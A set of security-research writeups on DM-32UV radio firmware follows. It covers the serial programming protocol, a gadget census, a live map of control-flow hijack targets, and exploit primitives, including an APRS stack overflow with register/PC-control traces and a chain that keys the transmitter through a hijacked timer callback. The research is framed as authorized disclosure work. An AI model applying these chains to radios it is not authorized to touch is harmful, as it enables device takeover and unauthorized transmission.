- `WritePort` @ **0x48f570** — args (buf, len, retries=0xa, flag); `this`=serial obj @ 0x4e9128.
- `ReadPort`  @ **0x48f630** — args (buf, len, timeout); returns bytes read.
- Port open/config cluster @ 0x48f486 (CreateFileA) … 0x48f4fa (SetCommTimeouts).

<a id="doc-firmware-writeups-dm32uv-cps-protocol-md--read-routine--0x449ae0-traced"></a>
#### Read routine @ ~0x449ae0 (traced)
Handshake strings in .data: `PSEARCH`@0x4e5ec8, `PROGRAM`@0x4e6164, `PASSSTA`@0x4e5ec0,
`PASWORD`@0x4e684c, `PCTESTM`@0x4e54a4, identify `AT+RdCmRsps`@0x4e680c.

CPS read sequence (generic path):
1. Identify (first phase): send **`AT+RdCmRsps`** (11 B), read ≤91 B, extract model → store at
   `[0x150c088]+0x800…`.
2. send **`PROGRAM`** (7 B) → expect **0x06**.
3. send **0x02** → read **14-byte ident**.
4. send **0x06** → expect 0x06.
5. send **`52 0A B0 10`** ('R',0x0a,0xb0,0x10) → read 20 B starting with 'W'(0x57) → send 0x06 → 0x06.
6. **block loop** addr=0,0x30,…,<0xf00: send **`52 <addrHi> <addrLo> 30`** → read **52 B** =
   `57 <hi> <lo> 30` + **48 data**; store data at `buf[addr]`; send **0x06** → 0x06.
7. send **`E`** (0x45) to exit (radio reboots out of PC mode).
Write path is the mirror (Program_Write; "WRITEINGDATA"); the block cmd family is 'R'/'W' + 16-bit
addr + length, like the RT-4D's `52 hi lo 5A` but with length 0x30 and a richer handshake.

<a id="doc-firmware-writeups-dm32uv-cps-protocol-md--on-hardware-result-over-the-digirig-serial-devcuusbserial-83120-2026-11-25"></a>
#### On-hardware result (over the digirig serial `/dev/cu.usbserial-83120`, 2026-11-25)
- The digirig serial **does reach the radio**: `PROGRAM` → **`06 90 98`** (ACK + 2-byte model id
  **0x9098**), reproducibly. So TX↔RX both work.
- **But the read does not complete:** after `06 90 98` the radio stops responding to `0x02`, `0x06`,
  the `52..` block reads, and to `AT+RdCmRsps`/`AT` — and it **reboots** (user-observed). Same result
  at any timing and with DTR high or low (RTS kept low so PTT never keys).
- Interpretation: the radio ACKs + self-IDs but **won't stay in PC mode** over the digirig. Most
  likely the digirig (an audio+PTT interface) lacks a programming line the DM-32 needs to *hold*
  program mode (it has TX/RX, enough for the initial ACK, but not the hold/handshake line), and/or the
  model-0x9098 path needs a step not in the generic routine. A genuine DM-32 programming cable is the
  likely requirement for a full read. Everything sent was read-side only (PROGRAM/0x02/0x06/E/AT) —
  no write/program commands, nothing on the radio was modified.

<a id="doc-firmware-writeups-dm32uv-cps-protocol-md--reusable"></a>
#### Reusable
`scratchpad/dm32uv_cps_dl/x/sfx/16` = the CPS exe; `cps.asm` = full i686 disasm. A Python reader
(handshake + 52-block loop) is drafted but blocked on the hold-line issue above.

<a id="doc-firmware-writeups-dm32uv-cps-protocol-md--v049-deep-re--live-result-2026-11-26--authoritative-sequence-confirmed-block-reads-blocked-by-cable"></a>
#### v049 deep RE + live result (2026-11-26) — authoritative sequence confirmed; block reads blocked by cable
Re-extracted the CPS v1.60 read fn (entry 16 of the SFX, embedded ZIP @0x10213; VA base 0x400000) and
traced the EXACT read handshake at 0x449d1e (after the AT+RdCmRsps identify branch):
- `PROGRAM` -> read 1 (to 500ms) == `06`
- `0x02`    -> read **14** (to 500ms), `cmp $0xe` (CPS wants a 14-byte ident)
- `0x06`    -> read 1 == `06`
- `52 0A B0 10` -> read **20** (to 500ms), byte0 == `0x57` 'W'
- `0x06`    -> read 1 == `06`
- block loop: `52 <addrHi> <addrLo> 30` -> read **52** (to **1000ms**), byte0==`0x57`, data = resp[4:52];
  then `0x06` -> `06`.  Command built at 0x449f36 (movb 0x52 / dh / bl / 0x30). Exit = `E`.

**Prior mistake found & fixed:** earlier readers used a *quiet-break* read and stopped the `0x02` ident at
8 bytes (`FF*8`), desyncing every later read. Corrected reader `cps_read2.py` uses FIXED-COUNT reads with
the CPS timeouts.

**Live v049 result over the digirig `/dev/cu.usbserial-83120`:**
- `PSEARCH`->`06 "DP570UV"`, `PASSSTA`->`50 00 00` (no pw), `PROGRAM`->`06`: all clean & reproducible.
- `0x02` ident = **`FF FF FF FF FF FF FF FF 90 98`** (10 bytes: blank serial + model 0x9098), NOT the
  CPS-generic 14-byte real ident. After the ident the radio is unresponsive to `0x06` and to every `52`
  block read (0 bytes, 1.5s strict waits).
- Line state makes NO difference: tested DTR, DTR+RTS, from port-open and asserted post-PROGRAM (PTT inert
  in program mode) — identical stall. No TX occurred.
- **Conclusion: this is a cable/hardware limit, not a software/protocol bug.** The digirig carries the
  command/ACK handshake but not the DM-32 programming *data* channel (the ident returns line-idle `FF`, so
  block data can't come through). A genuine DM-32 side-connector programming cable is required for a full
  codeplug read/write. `cps_read2.py` is correct and will complete the read the moment a proper cable is used.

<a id="doc-firmware-writeups-dm32uv-cps-protocol-md--resolved-2026-11-26--real-oem-read-protocol-works-full-codeplug-read-over-the-digirig"></a>
#### RESOLVED (2026-11-26) — real OEM read protocol works; full codeplug read over the digirig
Hypothesis B confirmed and fixed. The v1.60 fn 0x449ae0 path I'd traced (bare PROGRAM, 2B-BE addr,
len 0x30, 14B ident) is a LEGACY/fallback. The REAL OEM read (infamy/DM32-Protocol-Spec capture of
DP570UV fw DM32.01.01.046 + dmrconfig dm32.c) is:
1. `PSEARCH`->`06`+"DP570UV"; `PASSSTA`->`50 00 00`; **`SYSINFO`->`06`** (this step was missing).
2. **V-frame discovery:** send `56 00 00 <lenhint> <id>`, read `56 <id> <len>`+<len> payload. Enumerate
   id 0x0D(hint 0x40), 0x01..0x0B, 0x0D, 0x0E, 0x0F, 0x10. V0A payload = two u32 LE = config region
   (here 0x001000..0x0C8FFF). V01="DM32.01.01.046". V0F=contacts region 0x278000. (These frames set up
   the read / give the memory map.)
3. `47 00 00 00 00 01` -> `53`+5hdr+256B resource.
4. **Enter program with the PREAMBLE:** `FF FF FF FF 0C`+"PROGRAM" (12 B) -> `06`. (Bare "PROGRAM" also
   ACKs but leaves the radio in a half-state where 0x02 yields a dirty `FF*8 90 98` and block reads die.)
5. `02` -> **8-byte** ident `FF*8` (clean, no 90 98); `06` -> `06`.
6. **Block read (6-byte cmd):** `52 <addr:3 LE> <len:2 LE>` -> `57 <addr:3 LE> <len:2 LE> <data[len]>`,
   NO per-read ACK. len up to 0x1000 (4096). Pace ~120 ms between 4 KB blocks. Walk config region.
Working reader: `cps_read3.py`. Full 819200-byte config region (0x1000..0xC8FFF) read successfully over
the digirig `/dev/cu.usbserial-83120`, RTS/DTR deasserted (PTT-safe) -> `dm32uv_codeplug.bin`.
So the DIGIRIG IS FINE for reading — the earlier "needs a real cable" conclusion is retracted; the block
reads failed purely because of the wrong command format/preamble/missing SYSINFO+V-frames.
Channel parse (`chan_parse.py`, layout from infamy 05-DATA-STRUCTURES): channel bank = block type 0x12
(page+0xFFF byte), 16B header, 48B records, ch N at 0x10+(N-1)*48. Freq = packed BCD LE, MHz*100000
(145.975 -> `00 75 59 14`). mode=byte0x18>>4 (0 analog,1 digital); byte0x1D = CC(bits3-0)+TS(bit4).
**Bench radio (actually fw DM32.01.01.046, not .049) channel 9 = DMR, 145.975 MHz simplex, CC1, TS1;
APRS/data-RX display bit (0x1A bit2) = 0 (OFF).** Write path is the mirror (`57`+addr+len+data -> `06`);
NOT implemented/used (read-only).


---

<a id="doc-firmware-writeups-dm32-032-gadget-scan-md"></a>
## Firmware/writeups/DM32_032_GADGET_SCAN.md

<a id="doc-firmware-writeups-dm32-032-gadget-scan-md--dm-32uv-stock-032--op-gadget-scan--control-flow-options"></a>
### DM-32UV stock .032 — *OP gadget scan + control-flow options

Authorized coordinated-disclosure research on the owner's own DM-32UV (C-SKY CK803S, µC/OS-III).
Companion to `DM32_032_LIVE_TARGET_MAP.md` (where to land a write) — this doc is **what to do once PC is yours**.
Scan corpus: `scratchpad/stock_text.dis` = the genuine **.032** app text (189,555 insns, the live radio's flash).
No-NX / no-canary / no-ASLR / RWE RAM → every gadget address below is stable XIP flash and directly callable.

<a id="doc-firmware-writeups-dm32-032-gadget-scan-md--1-gadget-census-032-measured"></a>
#### 1. Gadget census (.032, measured)

| Class | Primitive | Count | Notes |
|-------|-----------|------:|-------|
| **ROP** | `rts` (0x783c) return sites | **439** | return-chaining terminators |
| ROP | arg-marshal `r0 <- ctrl ; … ; pop{..,r15}` | **134** | sets arg0 then returns into chain |
| ROP | arg-marshal r1 / r2 / r3 | **50 / 64 / 31** | → full **r0–r3 arg control** |
| **JOP** | `jmp rN` (0x7800\|rN<<2) | **86** | mostly `jmp r3`; dispatcher pivots |
| **COP** | `jsr rN` (0x7bc0\|…) | **102** | `jsr r1/r3/r4/r7…`; call-oriented |
| **SROP** | µC/OS ctx-restore `rte` epilogue | n/a | 0x44 frame → **full r0–r13+r15+PC+PSR** |
| **FSOP** | OS_TMR.CallbackPtr / SRAM vtables | 2 TMR + 5 tables | **self-triggering**, cleanest delivery |
| **DOP** | direct MMIO / flag writes | n/a | no PC hijack needed (LED, PTT bit) |

Representative gadgets (all .032, live):
- `r0<-[stack]` → `pop@0x30016a4`  ·  `r0<-r4` → `pop@0x30018fc`  (arg0)
- `r3<-[stack]` → `rts@0x3030dfc`  (sets the call target for a COP `jsr r3`)
- COP dispatch sites: `jsr r3 @0x30017fc`, `jsr r1 @0x30022e2`, `jsr r4 @0x300442c`
- JOP dispatch sites: `jmp r3 @0x300cdd4 / 0x300ce8e / 0x300d0bc`

**Delivery ranking:** FSOP (self-triggering, no chain needed) > SROP (one TCB write → total reg control) >
ROP/COP (needs a stack-pivot first on this no-stack-overflow-primitive target). For *this* radio the write
primitive is **bug#2 (DMR reassembler WWW)** or the **debuglink poke** — both land a single word wherever we
choose, which makes **FSOP the natural fit** (overwrite one fn-ptr, let the RTOS call it).

<a id="doc-firmware-writeups-dm32-032-gadget-scan-md--2-the-two-requested-control-demos"></a>
#### 2. The two requested control demos

<a id="doc-firmware-writeups-dm32-032-gadget-scan-md--2a-rx--tx-pivot--the-main-choice"></a>
##### 2a. RX → TX pivot  (the main choice)

**Primitive = the stock TX-key routine itself.** From `dm32uv-re`, `rf_tx_enable_sequence` is the whole
RX→TX transition in one call (re-read from source):

```c
rf_tx_enable_sequence(void){
    antenna_switch_select_gpio_24_22(0);       // RX→TX antenna path
    busy_wait_delay_loop_4arg(0x4b0|1000|800); // settle (per band mode)
    fd6818b_retune_and_reinit_sequence(freq);  // FD6818 → TX synth
    pa_band_select_vhf_uhf_gpio(1);            // PA on, band select
    tx_audio_dac_envelope_ramp(1,1,level);     // open the TX audio/DAC
    *PTR_DAT_0002b508 |= 1;                     // assert the final TX-on bit
}
```

**Chain (FSOP delivery — cleanest):**
1. Write `&rf_tx_enable_sequence` into a **self-triggering OS_TMR.CallbackPtr** —
   TMR#1 `0x3e140+0x08` (fires every 10 ticks) or TMR#2 `0x3ebb0+0x08` (every 6).
2. `OSTmr_Task` calls it on the next expiry → **radio keys TX**. No stack pivot, no args needed (void fn).

**Chain (ROP/COP alt, if landing in a stack frame via bug#1):** `pop r0…r3` (set band/level args) → `jsr r3`
with `r3 = &rf_tx_enable_sequence` (COP site `0x30017fc`), or just `rts` into it (439 return sites).

> ⚠️ **.032 address of `rf_tx_enable_sequence` is the one open item.** `dm32uv-re` symbols are **.048**
> (0x0002b440, IRAM). On .032 this IRAM routine is version-shifted. **Before any live fire**, re-map it once:
> signature-scan the .032 IRAM for the `busy_wait` immediate trio **0x4b0 / 0x3e8 / 0x320** in one function,
> or PTT-trace it live (peek the IRAM text while the owner keys the stock PTT). The *primitive and delivery
> are proven*; only the single live address needs confirming. TX stays conducted/attenuated + operator-gated.

<a id="doc-firmware-writeups-dm32-032-gadget-scan-md--2b-led-morse--dit--red-dah--green--alternating-colour"></a>
##### 2b. LED morse — dit = red, dah = green  (alternating colour)

**Pure DOP — no PC hijack, no stock function needed.** The bicolour status LED is two GPIOB bits
(from `dm32uv.dts` + decoded `gpio_set_output_bit`):

| Colour | dts pin | Bank | Register write |
|--------|--------:|------|----------------|
| **RED**   | `<&portb 0 0>` = 0x20 | B @ `0x14100000` | `*0x14100000 \|= 1` (bit0) / `&= ~1` off |
| **GREEN** | `<&portb 1 0>` = 0x21 | B @ `0x14100000` | `*0x14100000 \|= 2` (bit1) / `&= ~2` off |

Active-high; board init drives both low. **Caveat:** every stock SET of 0x20/0x21 is gated on settings bit
`block04[0x32] & 4` being clear (`tx_led_or_tone_off_conditional @0x03060a14`) — i.e. the LEDs must not be
disabled in the menu. Writing the register directly (below) bypasses that gate entirely.

**Demo A — debuglink only (safe, no code injection):** blink morse straight from the host over the poke
oracle, one register write per on/off:
```python
# live.py already connected; RED bit0, GREEN bit1 @ 0x14100000
import time
REG=0x14100000
def led(red,grn): poke(REG, (peek(REG,4)[0] & 0xFC) | (1 if red else 0) | (2 if grn else 0))
def dit(): led(1,0); time.sleep(0.12); led(0,0); time.sleep(0.12)   # red
def dah(): led(0,1); time.sleep(0.36); led(0,0); time.sleep(0.12)   # green
# "73":  --... ...--
for s in "dahdahditditdit ditditditdahdah".split(): pass  # drive dit()/dah() per symbol
```

**Demo B — on-radio stub (FSOP-triggered, fully autonomous):** inject a ~40-byte C-SKY stub (same mechanism
as the debuglink blob), point a TMR CallbackPtr at it; it runs the morse loop on the radio with no host:
```asm
; r0 scratch; red=bit0 grn=bit1 at 0x14100000; delay via a counted busy loop
movih r1, 0x1410 ; ori r1,r1,0x0000      ; r1 = &GPIOB
; dit (red):  ld r0,(r1); bseti r0,0; st r0,(r1); <delay 1u>; bclri r0,0; st r0,(r1); <delay 1u>
; dah (grn):  ld r0,(r1); bseti r0,1; st r0,(r1); <delay 3u>; bclri r0,1; st r0,(r1); <delay 1u>
; table-driven over a morse byte string, rts at end
```
LED pins/registers are **hardware-fixed → version-independent** (work on .032/.048/.049 unchanged).

<a id="doc-firmware-writeups-dm32-032-gadget-scan-md--3-honesty--safety"></a>
#### 3. Honesty / safety
- Gadget counts are **measured** from the .032 text; the two TMR targets + SRAM tables are **live-confirmed**
  (`DM32_032_LIVE_TARGET_MAP.md`). The LED pins are from the dts/decompile and the `0x14100000` bank is the
  **decoded** `gpio_set_output_bit` logic — verify with one peek-after-poke before claiming the blink on HW.
- The **only** unconfirmed address is `rf_tx_enable_sequence` on .032 (one re-map step, noted above).
- Nothing here has been *fired* on the radio — all writes stay staged until the owner authorises a live test,
  restore image (`m7ocm_mods/restore_stock_032_app.bin`) staged, bootloader never touched.


---

<a id="doc-firmware-writeups-dm32-032-live-target-map-md"></a>
## Firmware/writeups/DM32_032_LIVE_TARGET_MAP.md

<a id="doc-firmware-writeups-dm32-032-live-target-map-md--dm-32uv-stock-032--live-exploitation-target-map"></a>
### DM-32UV stock .032 — LIVE exploitation target map

Authorized coordinated-disclosure research on the owner's own DM-32UV. Everything below was read from the
**running genuine stock .032 firmware** on the real radio via the injected debuglink (peek), 2026-12-01.
Patched-stock + debuglink is live on the radio (see `dm32-stock-debuglink-patch` memory); UART0 = 83420.

<a id="doc-firmware-writeups-dm32-032-live-target-map-md--memory-layout-confirmed-live"></a>
#### Memory layout (confirmed live)
- **Flash XIP 0x03000000**: bootloader `0x03000000..0x0300BFFF` (recovery, never written) · app `0x0300c000..0x030e8000`
  · AMBE codec slot `0x030e8000..0x03100000`.
- **IRAM 0x00010000**: `.text` copy `0x10000..0x2f098`; data/BSS above; **µC/OS objects + handlers + TCBs ~0x39000..0x40000**.
- **Modem AHB SRAM 0x18000000**: dispatch tables/vtables `0x180008xx..0x18000bxx` · ALPU panic-dispatch (labeled
  "decoder") `0x18000e8c` · codec tables `0x18000e48+`.

<a id="doc-firmware-writeups-dm32-032-live-target-map-md--object-signatures-how-to-find-targets"></a>
#### Object signatures (how to find targets)
- **µC/OS kernel objects carry a 4-char ASCII type tag at +0x00**: `SEMA`(41 4d 45 53) `FLAG`(47 41 4c 46)
  `QUEU` `TMR `(54 4d 52 20) `MUTX`. NamePtr (flash) at +0x04.
- **OS_TMR** (VERIFIED live 2026-12-01): `TMR ` (`54 4d 52 20`) @+0, NamePtr(flash str) @+0x04,
  **CallbackPtr (fn-ptr) @+0x08**, CallbackArg @+0x0c, Period @+0x20, Reload @+0x24, **State byte @+0x2a**
  (0=UNUSED 1=STOPPED 2=RUNNING 3=COMPLETED). The dispatcher `OSTmr_state_dispatch_callback` (0x0306b4a0)
  calls it as `(CallbackPtr & ~1)(p_tmr, arg)` and **only when State==RUNNING** — a STOPPED timer's callback
  never fires, so a hijack there is inert until the timer is started.
- **OS_Q**: `QUEU` @+0, MsgQ in/out ptrs @+0x08/+0x0c, Entries @+0x10, **PendList @+0x18**.
- **SRAM vtable/dispatch**: a run of ≥3 flash code-ptrs (`0x0300c000..0x030e8000`) at `0x18000xxx`.
- **Registered handler record (IRAM)**: flash fn-ptr @+0x10 with magic `00 01 00 03` nearby (= TMR/obj header).
- **OS_TCB**: *no* ASCII tag — doubly-linked (NextPtr/PrevPtr into 0x3xxxx) with **StkPtr (RAM stack) as the first field**.

<a id="doc-firmware-writeups-dm32-032-live-target-map-md--live-census-032-0x380000x41000-2026-12-01-24-sema--11-flag--2-queu--3-tmr--0-mutx--tcbs-linked-list"></a>
#### Live census (.032, 0x38000–0x41000, 2026-12-01): 24× SEMA · 11× FLAG · 2× QUEU · 3× TMR · 0× MUTX · TCBs (linked list)

<a id="doc-firmware-writeups-dm32-032-live-target-map-md--targets--ranked-for-a-control-flow-hijack"></a>
#### TARGETS — ranked for a control-flow hijack
1. **OS_TMR.CallbackPtr @ object+0x08** — fires on expiry **only while State(+0x2a)==RUNNING**. The 3 live
   timers (object base / cb@+8 / name) are all **STOPPED on the idle screen** (on-demand — started by their
   event), so a callback hijack sits inert until that event starts the timer:
   - `TmrKey` @0x3908c → cb@0x39094 = `0x0301680c` (started on key press)
   - `DlyHnd` @0x3e138 → cb@0x3e140 = `0x03032a68` (started when a delay is armed)
   - `InputCursor` @0x3eba8 → cb@0x3ebb0 = `0x03058554` (started when editing an input field; safest — cosmetic)
   - CORRECTION: the prior map listed `0x3e140`/`0x3ebb0` as timer *objects*; they are the **callback fields**
     of the objects at 0x3e138 / 0x3eba8. A usable self-triggering target needs a **RUNNING** timer (none of
     these three qualify at idle) or an event-invoked fn-ptr (target #2).
2. **SRAM dispatch table `0x18000804`** — 147 code-ptrs (`0x0301xxxx`), in writable SRAM. Overwrite an entry →
   hijack the indexed indirect call. Largest attack surface; easiest WWW landing (contiguous, writable).
3. **SRAM vtables**: `0x18000a84`(3) · `0x18000ab8`(18) · `0x18000b10`(8) · `0x18000b38`(8).
4. **IRAM dispatch table `0x39058`** (10 code-ptrs `0x0301xxxx`).
5. **OS_TCB.StkPtr — stack pivot**: overwrite a TCB's StkPtr → next `OSCtxSw` restores a fake 0x44 frame →
   full r0-r13 + r15 + PC + PSR control (see `dm32-exploit-primitives-ucos`). TCBs are the Next/Prev-linked
   nodes in ~0x3fb00/0x3e08c/0x3fe10/0x3e964/... (confirm StkPtr-first per live dump before use).
   **UPDATE 2026-12-03 — FIRED & 1:1-VALIDATED ON HARDWARE (P6)** on the dbg2 debuglink build (c5e2572a): the
   pivot gives **10/10 attacker-chosen GPRs + PC**, identical QEMU and hardware. Refinements: the restore is
   **two-stage** → PC-control is at **StkPtr+0x40 AND +0x48** (app tasks resume 0x03067ea6 @ +0x48, the clean
   reversible slot); **+0x34 is r13, NOT the PC**; and **r4(+0x10)/r6(+0x18) must stay cloned** (restore
   trampoline derefs them). On that build the OS objects sit in **0x42xxx** (OSTCBCurPtr=0x42238,
   OSTCBHighRdyPtr=0x429e4, idle TCB 0x4284c) — the version/layout shift this file's caveat warns about, vs the
   0x3fxxx nodes surveyed here. **HighRdy is self-healing** (OSSched recomputes it each schedule);
   **OSTCBCurPtr corruption is the one QEMU↔HW discrepancy** (clean in QEMU, CPU-faults on silicon). Vector
   redirect via VBR[16]=0x10040 and the tick-hook @0x423ec are also HW-proven. Full writeup:
   `memory_corruption_primitives.md` + `rtos_flow_redirection_targets.md`.
6. **OS_Q / OS_SEM / OS_FLAG PendLists** (20 SEMA, 2 FLAG, 1 QUEU): corrupt the waiting-TCB pointer → hijack on
   post/signal.
- Candidate handler fn-ptrs harvested live: 0x0302ae90 0x0302d8d8 0x03031cb0 0x03032a68 0x030401e4 0x03053d54
  0x03054b7c 0x03059c90 0x03058554 0x03060134 (name via disasm; .048 symbol map is version-shifted vs .032).

<a id="doc-firmware-writeups-dm32-032-live-target-map-md--peripherals--primitives-verified-live-2026-12-01"></a>
#### Peripherals + primitives (verified live 2026-12-01)
- **GPIO = DesignWare APB**. Bank A `0x14020000`, **bank B `0x14100000`**, bank C `0x14110000`; each is the
  output **data reg (DR)** (RMW by `gpio_set/clear_output_bit`). **Pin input/level readback = DR+0x50**
  (`EXT_PORTA`, e.g. `0x14100050`) — *not* the DR. Red LED = bank B bit0 (pin 0x20), green = bit1 (pin 0x21);
  **PTT = bank B bit 11 (0x2b)** — never blind-toggle bank B. Note: the firmware drives the LED pins by radio
  state, so a host DR poke loses the race (LED stays off at idle even with the menu LED setting ON) — driving
  the LED needs on-radio code, not host DOP.
- **rf_tx_enable_sequence (RX→TX one-call key) = IRAM `0x0002b440`** on .032 (content-matched 139/144 B vs
  the .048 IRAM; only bsr displacements differ). Companion disable ≈ `0x0002b4a0` (verify before use).
- **Free scratch RAM (BSS): `0x00043000`**, a verified ≥10 KB zero block — safe to stage poked shellcode/data.
- **Injected RAM code executes** only when something calls into it; the debuglink poke writes RAM (flash is
  XIP read-only — a poke to `0x03xxxxxx` does NOT stick). A pivot must land PC via a *live* code path.

<a id="doc-firmware-writeups-dm32-032-live-target-map-md--how-the-bugs-reach-these"></a>
#### How the bugs reach these
- **bug#2 (DMR reassembler write-what-where)** → write a chosen fn-ptr (a TMR CallbackPtr @0x3e140, or a
  `0x18000804` table entry) → PC control on the next timer tick / indexed call.
- **bug#1 (addAprsRecord overflow, saved-r15)** → direct PC control.
- **debuglink peek/poke** → stage + observe any of these live (e.g. poke TMR#1 CallbackPtr, watch it fire),
  turning the above into a controlled, instrumented demonstration on the genuine stock.

<a id="doc-firmware-writeups-dm32-032-live-target-map-md--caveats--honesty"></a>
#### Caveats / honesty
- All addresses are **.032-live on THIS radio**; a different unit/version will differ (re-run the tag + code-ptr
  scans: `scratchpad/stockdbg/live.py`).
- This was a **peek-only** survey — nothing on the radio was poked (a live poke of these would hijack the running
  firmware). Fire a controlled test only deliberately, with the restore image staged.


---

<a id="doc-firmware-writeups-exploit-primitives-md"></a>
## Firmware/writeups/EXPLOIT_PRIMITIVES.md

<a id="doc-firmware-writeups-exploit-primitives-md--exploit-primitives-on-the-dm-32uv-ck803s--hr-c7000"></a>
### Exploit primitives on the DM-32UV (CK803S / HR-C7000)

**Authorized defensive research, owner's radio.** This document is the *primitive* companion to the
*payload* oracle (`RCE_WRITEUP.md`). The oracle answers **"what can a running exploit make the radio
do?"** (blink, beep, print, key up, Morse). This document answers the prior question: **"what are the
reusable exploitation primitives on this silicon, why do they work, and what does memory look like at
the instant each one fires?"** Every primitive below is tied to a construct we armed over the debug
link and to the exact hardware evidence (fault trace / PEEK) that proves it on the real CK803S — or is
explicitly labelled *conceptual* where we reasoned it but did not fire it.

Nomenclature is mapped from the mainstream desktop/server vocabulary (write-what-where, write4,
full register control, FSOP, ROP, gadgets, stack pivot, info leak) onto what those ideas *become* on a
no-MMU, no-NX, no-canary, no-ASLR microcontroller. Several "advanced" techniques collapse into trivial
ones here precisely because the mitigations they exist to defeat are simply absent.

---

<a id="doc-firmware-writeups-exploit-primitives-md--0-the-rules-of-the-game-platform-model"></a>
#### 0. The rules of the game (platform model)

| Property | Desktop/server | **DM-32UV main CPU** | Consequence for exploitation |
|---|---|---|---|
| CPU / ISA | x86-64 / AArch64 | **CK803S, C-SKY v2 (CSKYv2), little-endian, 16/32-bit variable-length** | gadgets are 2- or 4-byte aligned; `rts` = `jmp r15` |
| Virtual memory | MMU + page perms | **MPU only, region-based, no MMU** | protection is coarse; most RAM is one big RWX region |
| W^X / NX / DEP | enforced | **ABSENT** — `.ramfunc` linked **RWE**; injected RAM executes | **inject shellcode and jump to it**; ROP optional |
| ASLR | full | **ABSENT** — every VMA fixed | no leak needed; hard-code addresses from the ELF |
| Stack canary | `-fstack-protector` | **ABSENT** — no `__stack_chk_*`, not in CMake flags | overflow walks straight through the saved-reg block |
| RELRO / GOT | partial/full | n/a (no dynamic linker; direct calls) | no GOT to hijack; function pointers live in RAM structs |
| CFI / shadow stack | optional | **ABSENT** | any computed/return target is honoured until it faults |
| Fault behaviour | SIGSEGV | **vector 2 (access error) only on *unmapped* access/fetch**; in-range writes land **silently** | corruption is invisible until it hits *used* control data |

**Why "it gracefully does nothing" on a bad write.** The MPU maps RAM as a few coarse regions, not
per-page. A write to any *mapped* RAM address simply succeeds — no fault, no log — even if it clobbers
a neighbouring variable. A fault (`#RD0FAULT1 ... v=00000002`) is raised **only** when the CPU touches
an *unmapped* address or *fetches an instruction* from one. So a stray write is destructive **only if
the bytes it lands on are control data that gets used soon** (a saved return address, a function
pointer, a loop counter). That is exactly why our *targeted* smashes crash on cue while a *generic*
scribble often leaves the radio running with quiet, invisible corruption behind it.

<a id="doc-firmware-writeups-exploit-primitives-md--memory-map-from-rfoundry_dm32elf"></a>
##### Memory map (from `rfoundry_dm32.elf`)

```
 address          region                         perms   notes
 0x03000000 ┌───────────────────────────────┐   R-E     BOOTLOADER (0x03000000-0x0300BFFF)
            │  bootloader (update mode)      │           NEVER written by the flasher = recovery path
 0x0300C000 ├───────────────────────────────┤   R-E     .text  (code, 0x431C4)
            │  firmware code                 │
 0x0304F1C4 ├───────────────────────────────┤   R--     .rodata
 0x03060278 ├───────────────────────────────┤           .ramfunc LMA (flash copy, run from RAM)
            └───────────────────────────────┘
   . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .
 0x00010200 ┌───────────────────────────────┐   RWE **  .ramfunc (RAM)  <-- RAM is EXECUTABLE
 0x00013D48 ├───────────────────────────────┤   RW      .data
 0x00013F28 ├───────────────────────────────┤   RW      .bss  (0x1CBE4)  <-- globals + FreeRTOS task stacks
            │   pg_reasm      @ 0x0002381C   │           reassembly struct (construct 4)
            │   pg_object     @ 0x00023434   │           object w/ callback (construct 3)
            │   pg_sink       @ 0x0002344C   │
            │   pg_table      @ 0x00023450   │  <------   shellcode lands here & RUNS (no-NX proof)
            │   task stack    ~ 0x0002CF90   │           where the overflow faults fire
 0x00030B0C ├───────────────────────────────┤   RW      .stack (system/MSP, 0x804)
 0x00031310 └───────────────────────────────┘
```

`**` The `.ramfunc` segment is linked **RWE**, and empirically our shellcode at `0x23450` (in `.bss`)
executes — six payloads have run from there. The MPU does not enforce W^X on RAM.

<a id="doc-firmware-writeups-exploit-primitives-md--cskyv2-abi-what-registers-means-here"></a>
##### CSKYv2 ABI (what "registers" means here)

```
 r0  r1  r2  r3   arguments / r0 = return value          (caller-saved)
 r4 ............ r11   callee-saved  <-- restored from stack by the epilogue  == "saved registers"
 r12 r13              scratch                               (caller-saved)
 r14 = SP             stack pointer
 r15 = LR             link register (return address); rts == jmp r15
```

Non-leaf prologue `push {r4-r11, r15}` ... epilogue `pop {r4-r11, r15}` (the pop of r15 **returns**).
Therefore an overflow that reaches the saved block controls **r4-r11 AND the return PC in one shot** —
this is the platform's "full register control."

---

<a id="doc-firmware-writeups-exploit-primitives-md--1-primitive-ladder"></a>
#### 1. Primitive ladder

Each rung: **generic name → this-platform form → proving construct → hardware evidence → ASCII of
memory at the moment it fires → why.**

<a id="doc-firmware-writeups-exploit-primitives-md--11--linear-stack-overflow--full-register-control--pc-control"></a>
##### 1.1  Linear stack overflow → full register control + PC control

* **Generic:** overflow a stack buffer, overwrite the saved return address (and saved registers) to
  take the instruction pointer and the register file.
* **This platform:** no canary, so a forward copy with an unclamped length walks from the buffer
  straight through `{r4-r11, r15}`. On `pop {r4-r11, r15}` the CPU loads your bytes into the callee
  registers and **returns into your PC**. This is the strongest single-shot primitive here.
* **Proving constructs:** **1** (synthetic, `buf[32]`, saved r15 @ buf+36) and **5** = the *real*
  bug #1 (APRS `addAprsRecord`, 80-byte record buffer, saved r15 @ buf+116).
* **Hardware evidence (construct 5, this session):**
  ```
  #RD0FAULT1 n=02 v=00000002 pc=deadbeee lr=deadbeef sp=0002cf90
             r4=41414141 r5=41414141 r6=41414141 r7=41414141
             r8=41414141 r9=41414141 r10=41414141 r11=41414141
  ```
  r4..r11 = our `0x41` filler, pc/lr = our chosen `0xDEADBEEF` (low bit stripped on fetch → `…EE`).
  Construct 1 is the same mechanism with the smaller frame: `r4=41414141`, `pc=deadbeee`.

```
 APRS record overflow (construct 5 / bug #1), SP grows DOWN, copy writes UP:

   higher addr
   buf+116 ──►  [ saved r15 (return PC) ]  <= payload[116:120] = 0xDEADBEEF   ← PC CONTROL
   buf+112      [ saved r11            ]  <= 0x41414141
      ...       [ saved r10 .. r4      ]  <= 0x41414141  (eight callee regs)   ← REGISTER CONTROL
   buf+80  ──►  [ ... frame slack ...  ]  <= 0x41
   buf+0   ──►  [ 80-byte record buf   ]  <= 0x41  (memcpy dst, UNCLAMPED len)
   lower addr                            ▲
                     over-long APRS payload copied in forward ──┘
```
* **Why:** the epilogue is an unconditional restore-and-return; with no canary between `buf` and the
  saved block, nothing checks that the bytes it restores are the ones the prologue saved.

<a id="doc-firmware-writeups-exploit-primitives-md--12--write-what-where--write4-and-write-n"></a>
##### 1.2  Write-what-where → write4 and write-N

* **Generic:** write an attacker-chosen value to an attacker-chosen address ("write4" = one 32-bit
  write; "write-N" = a linear run).
* **This platform, two forms:**
